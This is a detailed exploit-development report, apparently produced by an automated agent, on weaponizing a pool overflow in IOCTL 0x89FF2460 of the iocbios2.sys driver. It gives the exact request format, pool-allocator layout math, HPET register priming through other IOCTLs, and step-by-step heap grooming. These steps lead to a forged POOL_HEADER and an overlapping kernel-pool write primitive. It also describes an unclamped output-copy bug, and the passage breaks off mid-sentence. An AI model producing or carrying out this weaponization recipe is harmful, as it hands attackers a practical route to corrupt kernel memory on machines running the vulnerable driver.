# Weaponizing the 0x89FF2460 HPET Pool Overflow (iocbios2.sys 6.5.4.1)

Agent: **pool-overflow-2460**
Work dir: `/Users/int/Downloads/PredatorSense_Acer_V3.00.3062_W11x64/extracted/PredatorSense_I_msi/msiextract/Intel/Intel(R) Extreme Tuning Utility/Drivers/IocDriver/64bit/ioc_vuln_poc/weaponization/pool-overflow-2460/`

---

## 1. Executive summary (top findings)

1. **The overflow is not an input memcpy.** `0x89FF2460` ignores everything after the
   first 8 input bytes. Input `qword = (size << 32) | selector`. `selector` must be one of
   **12 exact HPET physical addresses** (4 HPET blocks × offsets `0x00/0x10/0xF0`), and the
   driver does `MmMapIoSpace(selector, size, MmCached)` + `memcpy_s(SystemBuffer, size,
   mapped, size)`. **The overflow bytes are the HPET MMIO register file** (byte at
   `SystemBuffer+x` = HPET byte at `selector+x`). Content is therefore constrained — but
   partially attacker-controlled because HPET registers can be primed through the same
   driver with `0x248C+0x201C` (and partially by `0x2464`). On QEMU the 64-bit **main
   counter (`+0xF0`) and the three FSB route registers (`+0x110,+0x130,+0x150`) are full
   64-bit RW storage**; the counter can be frozen by clearing general config bit 0
   (`+0x10`).
2. **Exact allocation math (ntoskrnl 10.0.19041.1).** The target `SystemBuffer` is
   allocated by `NtDeviceIoControlFile` (RVA `0x5e10b7..0x5e10c6`) via
   `ExAllocatePoolWithQuotaTag(PoolType=0x204 = NonPagedPoolNxCacheAligned, NumberOfBytes=N,
   Tag='Io  ' (0x20206f49))`, where **N = max(InputBufferLength, OutputBufferLength)**.
   `ExAllocatePoolWithTag` (RVA `0x293794`) adds a 0x10 pool header + 0x40 cache-line pad:
   raw block **B = align16(N + 0x50)** for N ≤ 0xF90 (alignment dropped above that). The
   allocator splits a leading pad fragment: returned pointer **P is 0x40-aligned**, raw
   header is at `P-0x10-pad` (`pad ∈ {0,0x10,0x20,0x30}`), aligned header at `P-0x10`.
   **The next raw block's POOL_HEADER is at `P + d`, with `d = B - pad - 0x10`**; user
   payload capacity is exactly `d`.
3. **Deterministic next-header forgery → overlapping pool block.** Choose N so the overflow
   reaches `P+d`, prime the four 0x10-aligned HPET slots (`0xF0,0x110,0x130,0x150`) with the
   same crafted 64-bit header value `H`, and call `0x2460` with `size = d+0x10` and the
   selector parity that makes `S+d` land on a slot. The next raw block's 16-byte
   `POOL_HEADER` becomes **fully controlled 8 bytes (`PreviousSize, PoolIndex, BlockSize,
   PoolType, PoolTag`) + 8 zero bytes (`ProcessBilled/PoolTagHash`)**. When that victim block
   is freed, `ExFreePoolWithTag` (RVA `0x2689ec..`) trusts the forged header: with
   `BlockSize = 0x60` the real 0x120 block is inserted into the medium free list as a
   **0x600-byte block**. A follow-up allocation of class 0x600 (driver `0x2454/0x2464`
   temp block with attacker data, or a 0x5b0 SystemBuffer) then overlaps ~5 following
   class-0x120 blocks → controlled overlapping-pool write primitive. A concrete
   pad-agnostic choice is **N = 0xD0 (B = 0x120)**. The QEMU physical dump shows pool pages
   start blocks at page+0x50 (≡0x10 mod0x40), so the two pads are 0x20/0x00, d=0xF0/0x110,
   and the **single selector 0xFED00000** reaches both (HPET+0xF0 counter / HPET+0x110
   FSB0). If the page first block offset is ≡0 mod0x40 (pads 0x30/0x10, d=0xE0/0x100), the
   alternative selector is 0xFED00010 (HPET+0xF0/+0x110).
4. **New bug: `Irp->IoStatus.Information` is copied to the user output buffer without
   clamping to `OutputBufferLength`** (nt `IopCompleteRequest` RVA `0x140283672`: `memmove(
   UserBuffer, SystemBuffer, IoStatus.Information)`). `0x2460` returns `Information = size`,
   so with `OutputBufferLength=8` and `size=0x300` the kernel writes 0x300 HPET-derived bytes
   into the caller's output buffer (proven in QEMU on a 16-byte stack buffer and in the
   emulator). Same unclamped copy affects other Info>OutLen IOCTLs (`0x245C`, `0x248C`).
5. **Cross-agent composition:** the forged raw-header/free-list primitive pairs with
   `race-unknown1b8`'s `0x2460 → 0x2464` TOCTOU (0x2464 temp blocks are PoolType 0x200 and
   become same-class neighbours when N is chosen via the same formula), and with
   `pool-leaks-2018`'s slack leak (0x2018 S=0x38 reads stale DPC pointers from class-0x90
   slack; the 6-byte OOB stays inside cache-aligned slack, correcting the earlier
   "next POOL_HEADER" claim).

---

## 2. Exact root cause and request format

### 2.1 Dispatch path (`IocDispatchDeviceControl`, RVA 0x1570)

```
IOCTL 0x89FF2460:
  if InputBufferLength (Options) < 8            -> STATUS_BUFFER_TOO_SMALL 0xC0000023
  v60 = *(UINT64*)SystemBuffer                  ; input qword
  *(UINT64*)&MaxCount = v60
  if OutputBufferLength (Length) < 8            -> 0xC0000023
  if (!IocCallerHasAuditOrEnvironmentPrivilege(Irp)) -> 0xC0000061 (STATUS_PRIVILEGE_NOT_HELD)
  find low32(v60) in 12-entry table at RVA 0x4268 (file offset .rdata):
    0xFED00000, 0xFED00010, 0xFED000F0,
    0xFED01000, 0xFED01010, 0xFED010F0,
    0xFED02000, 0xFED02010, 0xFED020F0,
    0xFED03000, 0xFED03010, 0xFED030F0
  if not found -> 0xC0000022
  v81[0] = low32(v60);  v81[1] = 0  (zero-extended! disasm 0x14000208e: mov eax,ebx;
                                      mov [rbp-0x38], rax)
  v81[2] = high32(v60) = size
  IocReadPhysicalRange(Header=&v81, Destination=SystemBuffer, BytesRead=&Local)
      -> IocReadMappedPhysical(Dst=SystemBuffer, ByteCount=size, PA=zero_extend(low32(v60)))
           MmMapIoSpace(PA, size, MmCached) -> v
           memcpy_s(SystemBuffer, size, v, size)      ; dstsize == size: no truncation
           MmUnmapIoSpace(v, size)
      -> BytesRead = size
  Irp->IoStatus.Status = 0 (or 0xC0000001 on map failure)
  Irp->IoStatus.Information = size               ; <-- attacker size
  IofCompleteRequest(Irp, 0)
```

Exact input bytes (8 bytes):
```
offset 0: selector low32 (must equal one of the 12 addresses above)  e.g. 00 00 D0 FE
offset 4: size (ByteCount) little-endian, 32-bit                     e.g. 00 01 00 00 (0x100)
```
`InputBufferLength` and `OutputBufferLength` only have to be ≥ 8; the allocation size is
`N = max(InputBufferLength, OutputBufferLength)`. There is **no upper bound on size** in the
driver; `size` is passed as a 32-bit ByteCount to `MmMapIoSpace`/`memcpy_s`.

### 2.2 Gate

`IocCallerHasAuditOrEnvironmentPrivilege` calls `SeSinglePrivilegeCheck` for LUID 0x15
(SeAuditPrivilege) or 0x16 (SeSystemEnvironmentPrivilege) with `Irp->RequestorMode`.
For user-mode DeviceIoControl `RequestorMode=UserMode`; the privilege must be present and
enabled on the calling token (or thread impersonation token ≥ SecurityImpersonation).
Device SDDL (from unprivileged-gate): Everyone (WD) has `0x1201bf` including generic
read/write; device openable by everyone/low IL. Only `0x89FF2004` is gate-free.
So 0x2460 requires SeAudit or SeSystemEnvironment enabled (or the known kernel patch).

### 2.3 Exact SystemBuffer allocation (ntoskrnl 10.0.19041.1)

In `NtDeviceIoControlFile` (file offset/RVA 0x5e0844; wrapper at 0x5e07e0):
- Method from IoControlCode & 3 (here 0 = METHOD_BUFFERED).
- At `0x5e10aa..0x5e10c6`:
  ```
  edx = OutputBufferLength
  if (InputBufferLength > OutputBufferLength) edx = InputBufferLength   ; N = max(in,out)
  rcx = 0x204 if 11th arg (1 from Nt wrapper) else 0x200
  call 0x140287924            ; ExAllocatePoolWithQuotaTag(rcx=0x204, rdx=N, r8='Io  ')
  [IRP+0x18] = SystemBuffer   ; IRP->AssociatedIrp.SystemBuffer
  memmove(SystemBuffer, InputBuffer, InputBufferLength)
  if (OutputBufferLength > InputBufferLength)
      memset(SystemBuffer+InputBufferLength, 0, OutputBufferLength-InputBufferLength)
  IRP flags = 0x70 (BUFFERED_IO|DEALLOCATE_BUFFER|INPUT_OPERATION)
  IRP->UserBuffer (IRP+0x70) = OutputBuffer
  ```
- `0x140287924` is a 12-byte thunk: `mov r8d, 0x20206f49` (`'Io  '`); `call
  ExAllocatePoolWithQuotaTag`. So **tag = 0x20206f49 "Io  "**, **PoolType = 0x204**
  (NonPagedPoolNxCacheAligned; Nt wrapper passes 1; kernel-mode callers get 0x200).
- Core allocator `ExAllocatePoolWithTag` (0x2936ec → 0x293794):
  - `r14 = max(N,1) + 0x10` (POOL_HEADER).
  - if PoolType & 0x4 (cache-aligned): `r14 += ExPoolAlignment (0x40)`; if `r14 > 0xFE0`,
    subtract 0x40 and clear the cache-aligned bit.
  - `r14 = align16(r14)` → raw block **B**.
    For N ≤ 0xF90: `B = align16(N + 0x50)`; for N > 0xF90: `B = align16(N + 0x10)` (no pad).
  - For B ≤ 0x200 (small page path) or 0x201..0xF80 (free-list path) the block header is
    filled at raw block base `R`:
    `[R+0]=PreviousSize=0`, `[R+1]=PoolIndex`, `[R+2]=B>>4` (BlockSize in 0x10 units),
    `[R+3]=0x02|(0x04 if cache-aligned)` (PoolType byte: bit1=0x02 NX/nonpaged marker,
    bit2=0x04 cache-aligned), `[R+4..7]=PoolTag`, `[R+8..15]=0` for non-quota; quota path
    stores an encoded pool cookie/thread pointer at +8.
  - Cache alignment helper `0x14029505c` (called when PoolType bit2 set):
    - clears bit2 of raw PoolType (raw header becomes 0x02);
    - computes `pad = (-0x10 - R) & 0x3f` (so `R + pad + 0x10` is 0x40-aligned, pad ∈
      {0,0x10,0x20,0x30});
    - writes a new **aligned header** at `R+pad`: `PreviousSize=pad>>4`,
      `BlockSize=(B-pad)>>4`, `PoolType=0x06`, same PoolIndex/PoolTag;
    - if pad>>4 > 1 writes `QWORD[R+0x10] = cookie ^ (R+pad)` (a back-pointer for coalescing);
    - returns `P = R + pad + 0x10`.
  - Therefore per-block layout:
    ```
    R-0x10 ...                previous block
    R      +0x00 raw POOL_HEADER (16B)  PoolType=0x02, BlockSize=B>>4
    R+0x10 ... pad region (if any)
    R+pad  +0x00 aligned POOL_HEADER (16B) PreviousSize=pad>>4, BlockSize=(B-pad)>>4, PoolType=0x06
    P=aligned+0x10            returned SystemBuffer
    P+0 ... P+(B-pad-0x10-1)  user capacity = d bytes
    R+B = P+d                 next raw block's POOL_HEADER (next raw block base)
    ```
    Note raw header and aligned header differ only when pad > 0; the next block starts at
    `R+B = P + (B-pad-0x10) = P+d`.

### 2.4 ExFreePoolWithTag uses the raw header (RVA 0x2689ec)

Relevant sequence:
```
0x268a46: rbx = P - 0x10                     ; aligned header (or raw if pad=0)
0x268a4a: al = [rbx+3] (PoolType); test al,0x04
           if cache bit set -> 0x268bfa:
             eax = word [rbx] ; ecx = low byte = aligned.PreviousSize
             rbx = rbx - PreviousSize*0x10  ; back to raw header R
             or byte [rbx+3], 0x04          ; set cache bit on raw PoolType
0x268a55: PoolTag = [rbx+4]
          PoolType = [rbx+3]
          BlockSize byte = [rbx+2]  (note: low byte of word [rbx+2])
          block_bytes = BlockSize * 0x10
0x268b40: if 0x201 <= block_bytes <= 0xF80 -> medium free-list insertion
              (pool free list array via [pool_desc+0x28], tag hash/counters,
               ExpInsertFreeList helper 0x1403a57a0)
          else -> call 0x1402694ac (small-block page free / large path)
```
**Important:** for cache-aligned blocks free uses the **raw** header's `BlockSize` (full raw
block B), not the aligned header's reduced BlockSize. The aligned header supplies only
`PreviousSize` for finding the raw base and the cache bit to enter the cache path. This is
why overwriting a raw header with a forged BlockSize works even for cache-aligned victim
SystemBuffers, and why an attacker can make a 0x120-byte raw block be inserted as a
0x600-byte (or any 0x210..0xF80) free block.

---

## 3. Overflow content source: HPET MMIO and how to control it

### 3.1 Live QEMU HPET dump (`PROBE.TXT`, selector 0xFED00000, size 0x400)

```
caps  0x000: 01 a2 86 80 80 96 98 00  = 0x009896808086a201
   (vendor 0x8086, legacy cap, num_timers-1=2 => 3 timers, 64-bit counter, 100ns period)
cfg   0x010: 0x0000000000000003 (ENABLE|LEGACY initially)
isr   0x020: 0
ctr   0x0F0: increments (e.g. 0x00000004903e783c)
t0    0x100: 0x0000000400000134  cmp0 0x108: 0x00000000904f3c08
fsb0  0x110: 0
t1    0x120: 0x0000000400000130  cmp1 0x128: 0x00000000ffffffff
fsb1  0x130: 0
t2    0x140: 0x0000000400000130  cmp2 0x148: 0x00000000ffffffff
fsb2  0x150: 0
```
- HPET blocks 1..3 (`0xFED01000/0x2000/0x3000`) read **all zero** in QEMU (size 0x40 dump).
- Bytes `0x400..0xFFF` and beyond in block 0 read zero (`size=0x1000` read: nonuniform=0).
  So for `size > 0x400`, the overflow continues with **zeros** (at least to 0x1000).
  (Independently corroborated by dynamic-qemu-runner: 0x2460 at 0x400/0x1000/0x2000 reads
  zeros past 0x400; counters live. physical-read-primitive's FINAL sweep also confirmed
  0x2460 at 0xFED00000 with len 0x1000..0x1000000 (16 MB) all return ok — no 0x1000 cap
  for 0x2460; larger lengths are PTE/hole dependent.)
- QEMU write-mask probe (write `0x1122334455667788` through `0x248C+0x201C`, read back
  with 0x2460):
  | HPET off | readback | conclusion |
  |---|---|---|
  | 0x000 | 0x009896808086a201 | caps RO |
  | 0x010 | 0 | config keeps only bits 0-1 (ENABLE/LEGACY) |
  | 0x030,0x040,0x0E0,0x0F8,0x180,0x1F0,0x300 | 0 | reserved writes ignored |
  | **0x0F0** | **0x1122334455667788** | **main counter full 64-bit RW** |
  | 0x100 | 0x0000000400007738 | timer0 config masked (~0x7F7E) + forced high dword 4 |
  | **0x108** | **0x0000000055787168*** | timer0 comparator RW (exact in marker test: 0x8877665544332211) |
  | **0x110** | **0x1122334455667788** | **timer0 FSB route full 64-bit RW (QEMU)** |
  | 0x120 | 0x0000000400007738 | timer1 config masked |
  | 0x128 | 0x00000000ffffffff | timer1 comparator (stays 0xffffffff in QEMU probe) |
  | **0x130** | **0x1122334455667788** | **timer1 FSB route full 64-bit RW** |
  | 0x140 | 0x0000000400007738 | timer2 config masked |
  | 0x148 | 0x00000000ffffffff | timer2 comparator |
  | **0x150** | **0x1122334455667788** | **timer2 FSB route full 64-bit RW** |
  (*comparator0 readback in the mask test was perturbed by the timer config write enabling
  periodic mode; in the controlled marker test, config0=0x2230 (bit3=0) and comparator0
  preserved 0x8877665544332211 exactly.)
- Priming path: `0x89FF248C` (4-byte low physical address → sets Extension->Unknown1B8[0]=1
  and caches address) + `0x89FF201C` (input `[size:4][port:1][value:1][data:size]`, inlen ≥
  size+7, outlen ≥4) maps the cached physical address with `MmMapIoSpace(...,0xC00,
  MmNonCached)` and memcpy_s's `size` data bytes there (plus `__outbyte(port,value)` DPC).
  Setting cached address = 0xFED000F0 and writing 8 bytes sets the HPET counter; same for
  0x110/0x130/0x150. Setting cached address 0xFED00010 and writing qword 0 stops the
  counter (general config=0) so the counter stays at our chosen 64-bit value.
- `0x2464` alternative: only validates selector in the 4-entry list
  `{0xFED00010,0xFED01010,0xFED02010,0xFED03010}` and writes `size` attacker bytes there;
  on QEMU that is only the general-config register (bits 0-1 effective), so not sufficient
  for arbitrary 64-bit values; it is useful for stopping/controlling HPET config.
- **Control slots usable for a crafted 64-bit value**: HPET offsets `0xF0` (counter) and
  `0x110/0x130/0x150` (FSB routes) are 0x10-aligned and full 64-bit RW in QEMU (and 0x108
  comparator0 if timer0 not made periodic). They can all be written with the same 64-bit
  header qword `H`; offsets +8 after each (`0xF8,0x118,0x138,0x158`) are reserved zeros, so
  a 16-byte forged POOL_HEADER is always `H || 8 zero bytes`.

---

## 4. Deterministic heap-grooming / header-forgery design

### 4.1 Core construction

Given chosen `N = max(InLen,OutLen)` and raw block `B = align16(N+0x50)` (N ≤ 0xF90):
`d = B - pad - 0x10` is the offset from P to the next raw block's header. For the
overflow to forge that header with qword `H`:
- prime HPET slots `0xF0,0x110,0x130,0x150` = `H`, freeze counter (`HPET+0x10 <- 0`);
- choose selector `S ∈ {0x00,0x10,0xF0}` and oversize `size` such that `S + d ∈
  {0xF0,0x110,0x130,0x150}` (or comparator0 for offset +8 partial);
- set overflow `size = d + 0x10` (overwrites exactly the next raw 16-byte header; if the
  next block is cache-aligned with its aligned header at +pad, leaving it untouched so free
  resolves back to our forged raw header).
With `H` = `[PreviousSize=0, PoolIndex=0, BlockSize=0x60, PoolType=0x02, PoolTag='TCTV'
(0x56544354)]` the 16 header bytes are:
```
00 00 60 02 54 43 54 56  00 00 00 00 00 00 00 00
^Pre ^Idx ^BS ^PT ^PoolTag      ^ProcessBilled/PoolTagHash (0)
```
(BlockSize byte 0x60 means 0x600 bytes; PoolType 0x02 non-cache NonPagedPoolNx; on free
the cache path ORs 0x04 → 0x06.)

### 4.2 Pad-phase coverage (single call vs two pads)

The raw-block start `R` of a small/mid pool page is 0x10-granular and pages are 0x1000
aligned; `pad = (-0x10 - R) & 0x3f`. Blocks on a page are stride B, so `R mod 0x40` cycles
in steps of `B mod 0x40`.

- **If `B mod 0x40 == 0x20`** (e.g. B=0x120, N=0xD0): only **two pad values** occur,
  differing by 0x20 → only two `d` values, differing by 0x20. Because our controllable
  slots are spaced 0x20 (0xF0,0x110,0x130,0x150), both `d` values can land on slots with
  one selector:
  - page first block at page+0 (first_off=0): R mod0x40 = 0 or 0x20 → pad = 0x30 or 0x10
    → d = 0xE0 or 0x100. **Selector S=0x10 (0xFED00010): S+d = 0xF0 (counter) or 0x110
    (FSB0).** One selector works for every block index.
  - first_off ≡ 0x10 mod 0x40 (measured Windows QEMU layout is first_off=0x50): R mod0x40
    = 0x10 or 0x30 → pad = 0x20 or 0x00 → d = 0xF0 or 0x110. **Selector S=0
    (0xFED00000): S+d = 0xF0 or 0x110.** One selector works for every block index.
- **If `B mod 0x40 == 0`** (e.g. B=0x140 → N=0xF0; B=0x180 → N=0x130): pad is constant
  for the whole page. For first_off=0 pad=0x30 → d=B-0x40; B=0x140 gives d=0x100 (S=0x10
  →0x110), B=0x180 gives d=0x140 (S=0x10 →0x150). For first_off=0x10 pad=0x20 → d=B-0x30;
  B=0x140 gives d=0x110 (S=0 →0x110), B=0x180 gives d=0x150 (S=0 →0x150). Nice
  deterministic single-call choices if first_off is known.
- **If first_off unknown**: measured QEMU/Windows 10 19041 layout = **0x50** (page header
  0x50 bytes; see §6.1b), so use S=0 for N=0xD0. On a build/hardware with a different page
  header offset, measure it or try the two selector parities (S=0 vs S=0x10) with a
  harmless victim/leak oracle. On 19041 default `ExPoolAlignment=0x40` (global at RVA
  0x140cfb5b8 initialized from 0x140cfa0c8=0x40).

### 4.3 Concrete N/selector recipes

| Target raw class B | N (max in/out) | pad/d (first_off=0) | selector | S+d slot | notes |
|---|---|---|---|---|---|
| 0x60 (8..0x10 req) | N=8..0x10 | pads 0x30/0x10 (B mod 0x40=0x20? 0x60 mod=0x20) → d=0x20/0x40 | none in slots (d too small) | next header only 0x20..0x40 away, HPET config/zeros | not usable for forged H; use for generic overflow/DoS |
| 0x90 (0x78 driver SIMS block; N=0x40) | N=0x40 | B mod0x40=0x10 → pads cycle 4 values | matches pool-leaks slack | header 0x... | good for 0x2018 slack leak but 4 pad phases; header crafting not direct |
| **0x120** | **N=0xD0** | pads 0x20/0x00 (measured first_off=0x50 → 0x10 mod0x40) | **0x00 (0xFED00000)** | 0xF0/0x110 | **recommended**; single selector for both phases; use 0x10 if page first_off≡0 mod0x40 |
| **0x140** | **N=0xF0** | measured first_off=0x50 → raw mod0x40=0x10 → pad=0x20 → d=0x110 | 0x00 | 0x110 | constant pad, single-shot |
| **0x180** | **N=0x130** | measured first_off=0x50 → pad=0x20 → d=0x150 | 0x00 | 0x150 | constant pad |
| 0x200 | N=0x1B0 | ... | header beyond controllable HPET slots (0xF0+0x1B0>0x150) | no |

For B=0x120 on first_off=0, N=0xD0; the QEMU probe's exact overflow call used N=0x10/B=0x60
so it only demonstrated adjacency patterns, but the same nt code path is emulator-proven
for N=0xD0 in `emulator_2460_proof.txt`.

### 4.4 Victim placement and free trigger

The block immediately **after** the vulnerable SystemBuffer's raw block is the target.
Because small pool pages hold a single raw block class B, the victim must be a same-class
allocation:

- **Concurrent METHOD_BUFFERED IOCTL SystemBuffer** (tag `'Io  '`, same 0x204 allocator):
  any other DeviceIoControl/FSCTL with max(in,out) chosen to give raw class B can be held
  in flight by a thread blocked in the kernel (or merely looping). When it completes,
  `IofCompleteRequest` frees the SystemBuffer → ExFreePoolWithTag resolves our forged raw
  header. A thread can call a *slow* buffered IOCTL on another device or loop an iocbios2
  IOCTL (0x2484/0x2488/0x2018/0x201C queue a DPC to the BSP and wait; with many threads
  there are briefly live SystemBuffers on the same size-class page).
- **Driver temporary blocks in another thread** (`0x2454`/`0x2464`):
  `ExAllocatePoolWithTag(PoolType=0x200, size, 'IMRW'=0x57524d49)` (first) and
  `'MMRW'=0x57524d4d` (second), freed before return. These use the same NonPagedPoolNx
  pool and raw class formula (no cacheline pad). Choose the 0x2464 input size so its
  temp block class equals B (e.g., first block `v66 = Ebx+8`; for B=0x120 choose Ebx such
  that align16(v66+0x10)=0x120 → v66 ∈ 0x101..0x110 → Ebx=0xF9..0x108). They are
  attacker-filled by `memcpy_s(..., MasterIrp, v66)` and freed inside the call, so a
  concurrent 0x2460 overflow can hit a live block and its free will execute the forged
  header. This composes with `race-unknown1b8`'s 0x2460→0x2464 TOCTOU.
- **Leaked/pinned block** via 0x2464 second-allocation failure (returns NTSTATUS 0xE and
  leaks the first 0x78/attacker block) can be used to pin a chosen class block and shape
  adjacency; note the block is not freed, so use another block as the victim.
- To improve determinism: fill the class-B page with concurrent allocations; use
  `0x2018` (S=0x38 for class 0x90, etc.) slack reads to identify which class/block was
  reused (stale DPC/driver pointers); free a block immediately before the vulnerable call
  so its page slot becomes the SB; choose block index parity so pad matches the selector
  (for B mod0x40=0x20, both parities are handled by the same selector anyway).

### 4.5 From forged header to controlled overlapping write

1. Overflow forges victim raw header `H` with `BlockSize=0x60` → victim free computes
   `block_bytes = 0x60*0x10 = 0x600`, which is in the medium range (`0x201..0xF80`), so
   `ExFreePoolWithTag` runs the medium free-list insertion (`0x268bb4..0x268bf5`) with
   header address = victim raw header (R_v). The block is now a 0x600-byte free block in
   the 0x600 class, even though the page is formatted for 0x120-byte blocks.
2. Follow-up allocation of raw class 0x600:
   - **Driver 0x2454/0x2464**: choose input `Ebx = 0x5e0` → first alloc size
     `v21 = Ebx+8 = 0x5e8` → raw B = align16(0x5e8+0x10) = 0x600. The allocator returns
     the forged block at R_v; driver does `memcpy_s(v23, v21, MasterIrp, v21)` copying
     up to 0x5e8 attacker-controlled bytes from the SystemBuffer into
     `R_v+0x10 .. R_v+0x5f7`. Those bytes overlap the raw headers/data of the next
     neighbour blocks in the old 0x120 page (offsets shown in the emulator proof:
     0x120,0x240,0x360,0x480,0x5a0 from R_v are all within 0x600). The second 0x2464
     allocation (`v25=0x5ec`, block 0x600) also consumes a 0x600 block; second-alloc
     failure path leaves v23 leaked.
   - **Another METHOD_BUFFERED call with N=0x5b0** (cache-aligned B=align16(0x5b0+0x50)=
     0x600): the allocator splits this 0x600 block for cache alignment (writes handles
     at R_v+pad2 etc.) and the I/O manager copies up to N=0x5b0 input bytes at P2 over the
     neighbouring blocks.
3. This yields a **controlled pool overwrite** over 5+ neighbouring class-0x120 blocks,
   with attacker data from a user buffer (better than HPET-derived content). Typical
   targets: adjacent SystemBuffers (corrupt their IO_STACK/IRP-returned data), driver
   temp blocks, or any same-class kernel object allocated in the overlapped region
   (e.g., Event/IRP objects; confirm class with pool tag/leak). Repeating the forgery with
   different BlockSize values (0x21..0xF8) gives arbitrary fake free-block sizes and
   overlap lengths (0x210..0xF80), allowing fine control of which neighbours are covered.
4. Alternative target with the same forged header: set `BlockSize` to a value ≤0x20
   (e.g. 0x01→0x10 bytes) or ≥0xF9 (0xF90..0xFF0 bytes) to send `ExFreePoolWithTag` down
   the `0x1402694ac` small/large path; or set `PoolType`/`PreviousSize` to choose a
   different cache/session path (investigate for double-free/coalescing primitives; not
   dynamically tested beyond the medium path).

### 4.6 Direct payload overwrite without going through a free

If the victim block need not be freed, the same overflow writes the victim's aligned
header and payload with HPET register contents. The attacker can place arbitrary 64-bit
values at HPET offsets `0xF0,0x108,0x110,0x130,0x150` (and partial timer configs), so
choosing N/S to align a desired victim field with one of these slots writes a chosen
64-bit value there. E.g., with victim raw at R_v and victim payload at P_v=R_v+pad_v+0x10,
the comparator0/FSB slots can overwrite a specific qword in the victim at known offset
(offset modulo alignment constraints as in §4.2). For cache-aligned victim payloads the
victim aligned header sits at R_v+pad_v; if overflow length extends through it, HPET
bytes overwrite its PreviousSize/BlockSize unless planned (keep the overflow stopping at
the raw header for header-forgery fusion, or map HPET slots to craft both headers).

---

## 5. New bug: unclamped IoStatus.Information → user output overrun

Disassembly of nt `IopCompleteRequest` (ntoskrnl 10.0.19041.1 RVA 0x140283672):
```
140283672: mov eax,[rbx+0x30]      ; IoStatus.Status
           ... check status ...
140283695: mov r8,[rbx+0x38]       ; IoStatus.Information   (no clamp to OutputBufferLength)
140283699: mov rdx,[rbx+0x18]      ; Irp->AssociatedIrp.SystemBuffer
14028369d: mov rcx,[rbx+0x70]      ; Irp->UserBuffer (OutputBuffer)
1402836a1: call memmove(rcx, rdx, r8)
```
- For `0x2460`, `Irp->IoStatus.Information = size` (up to 32-bit). `NtDeviceIoControlFile`
  only probed `OutputBufferLength` bytes at entry. If `size > OutputBufferLength`, the
  kernel copies `size` bytes from SystemBuffer (which the driver also overwrote with that
  many HPET bytes) to the user output buffer.
- **QEMU proof (probe1):** device call with `InputBufferLength=8`, `OutputBufferLength=16`,
  `size=0x300` into a 16-byte stack array returned success, `ret=0x300` and wrote 0x300
  bytes (HPET caps first 16 = `01a28680809698000000000000000000`) across the caller's stack
  frame; caller survived because its stack frame had a large `buf[0x1200]`. (In a second
  call with `size=0x2000` into a 0x1200 buffer, DeviceIoControl returned ERROR_NOACCESS
  (998) after the out-of-range copy faulted, showing the kernel copy is SEH-contained.)
- **Emulator proof:** `[4]` in `emulator_2460_proof.txt`: outlen=8, Info=0x300, copied=0x300
  bytes, first16 = HPET caps.
- Exploit uses: (a) controlled user-mode buffer overflow in any process that calls the
  IOCTL with small output buffer while attacker controls input size (e.g., privileged
  service path), content = HPET bytes (15/16 bits controllable via HPET slots); (b) API/
  contract bug for sibling primitives (0x245C Info=8 with OutLen<8, 0x248C Info=4, etc.).
  Note the kernel reads `size` bytes from the SystemBuffer (already HPET-written), so not
  a pool leak unless the driver failed to write some bytes.

---

## 6. What was dynamically proven vs statically reasoned vs unproven

### 6.1 Live QEMU WinPE proofs (`PROBE.TXT`, probe binary `ioc_probe2.exe` in `probe_run2.raw`, used generic `winpe_exp.iso` from dynamic-qemu-runner)

- Device open/start service, HPET block 0 read at selector 0xFED00000/0xFED00010/0xFED000F0
  (sizes 0x400/0x400/0x200) with exact caps/config/timer/counter values above.
- HPET blocks 1–3 (`0xFED01000` etc.) read zero; block 0 `0x400..0xFFF` reads zero.
- Write mask matrix for 23 HPET offsets via real `0x248C+0x201C` path; identified
  full-64-bit RW slots `0x0F0,0x110,0x130,0x150`, config mask, reserved zero.
- `0x2460` overflow call with `InLen=8, OutLen=16, size=0x300, selector=0xFED00000`:
  success, `ret=0x300`, `out[0:16]` = HPET caps; kernel copied 0x300 bytes into caller's
  16-byte stack buffer (user output overrun proof; see `PROBE.TXT` from probe1). A second
  run (`PROBE2.TXT`, `probe_run2.raw`, `probe_run3.raw`, fixed larger user buffer) repeated
  the same HPET dump/write-mask/overflow results (`overflow call ok=1 ret=0x300`; the
  printed `out[0:16]=cccc...` line was from the unused stack array, the HPET copy landed in
  `outp` as expected and `user_out[16:48]` printed the zero HPET reserved bytes).
- `0x2460 size=0x1000` read succeeded (zeros beyond 0x400); `size=0x2000` into a 0x1200
  user buffer returned err=998, showing user-copy/probe boundary.
- `0x2460` marker experiment: primed counter=0x1122334455667788, comparator0=0x8877...,
  fsb0=0x1011..., fsb1=0x2021..., fsb2=0x3031..., then dump confirmed all exact (counter
  frozen by writing general config 0 first); overflow call returned success ret=0x300.

### 6.1b Live QMP physical-memory dump of the real QEMU pool page (`probe_run3.raw`, dump `/tmp/pool2460_dump.bin`, 2 GB pmemsave)

The 2 GB physical memory dump was searched for the unique HPET marker qwords of the
overflow (probe2/3: counter 0x1122334455667788 at HPET+0xF0, fsb0 0x1011121314151617 at
+0x110, fsb1 0x2021222324252627 at +0x130, fsb2 0x3031323334353637 at +0x150, size=0x300).
The overflowed SystemBuffer was found at **physical 0x136a0e40** (page 0x136a0000,
offset 0xe40, 0x40-aligned):

```
0x136a0e30 (raw POOL_HEADER, page+0xe30 = 0x50 + 37*0x60):
  00 00 06 0a 49 6f 20 20 e5 dc f2 dd ad b7 b2 21
  Prev=0x00 PoolIndex=0x00 BlockSize=0x06(0x60 bytes) PoolType=0x0a
  PoolTag='Io  ' (0x20206f49)  [8..15]=quota cookie 0x21b2b7adddf2dce5
0x136a0e40 (SystemBuffer P):
  01a28680809698000000000000000000 ...  (HPET bytes 0..; caps at +0)
  +0x0F0 = 0x1122334455667788  (counter marker)
  +0x108 = 0x000000005577cdc6  (cmp0; hardware-updated value, not marker)
  +0x110 = 0x1011121314151617  (fsb0 marker)
  +0x130 = 0x2021222324252627  (fsb1 marker)
  +0x150 = 0x3031323334353637  (fsb2 marker)
```
Observations proving the layout:
- Pool page blocks are at **page + 0x50 + k*0x60** (page metadata occupies the first 0x50
  bytes): page+0xe30 is k=37; other headers on the page are at 0x50, 0xb0, 0x110, ...
  0xd70, 0xdd0, 0xe30, 0xe90, 0xef0, 0xf50, 0xfb0 — stride exactly 0x60.
- For B=0x60 with raw R=page+0x50+k*0x60: R mod 0x40 alternates 0x10,0x30 → pad =
  (-0x10-R)&0x3f alternates 0x20,0x00. At k=37 R=0xe30 (mod 0x30) → pad=0, so raw header
  == aligned header and P=0xe40. PoolType 0x0a = 0x02 (NX) | 0x08 (quota-charged bit set
  by ExAllocatePoolWithQuotaTag); cache bit 0x04 is clear because the align helper clears
  it before the pad==0 early return (and free skips the cache path). Other blocks on the
